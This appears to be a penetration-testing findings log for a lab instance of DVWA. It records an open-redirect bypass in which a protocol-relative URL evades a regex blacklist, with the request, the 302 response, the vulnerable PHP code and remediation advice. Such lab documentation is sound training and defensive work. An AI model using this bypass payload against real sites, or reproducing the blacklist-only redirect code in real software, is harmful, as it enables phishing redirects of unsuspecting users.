# Findings Log — DVWA Open HTTP Redirect, Security: Medium

## F-001 — Protocol-relative URL bypass defeats absolute-URL blacklist
- Phase: exploitation
- Status: confirmed
- Severity: medium
- Target/endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/open_redirect/source/medium.php
- Timestamp: 2026-08-18T13:29:40Z
- Description: MEDIUM blocks only `http://` and `https://`, but accepts protocol-relative URLs. Using `//example.com/medredir20260818` still caused an external redirect.
- Evidence:
  - Command: GET `/dvwa/vulnerabilities/open_redirect/source/medium.php?redirect=//example.com/medredir20260818&proof=or-medium-20260818`

HTTP Request
```http
GET /dvwa/vulnerabilities/open_redirect/source/medium.php?redirect=//example.com/medredir20260818&proof=or-medium-20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
```

HTTP Response
```http
HTTP/1.1 302 Found
location: //example.com/medredir20260818
```
- Impact: Attackers can still redirect users off-site despite the blacklist.
- Remediation: Use an allowlist of local path identifiers instead of scheme blacklisting.
- Vulnerable code:
```php
if (preg_match ("/http:\/\/|https:\/\//i", $_GET['redirect'])) {
    http_response_code (500);
} else {
    header ("location: " . $_GET['redirect']);
}
```
- Why it is vulnerable: the regex ignores protocol-relative targets.
- File/path reference: `D:\xampp\htdocs\dvwa\vulnerabilities\open_redirect\source\medium.php`
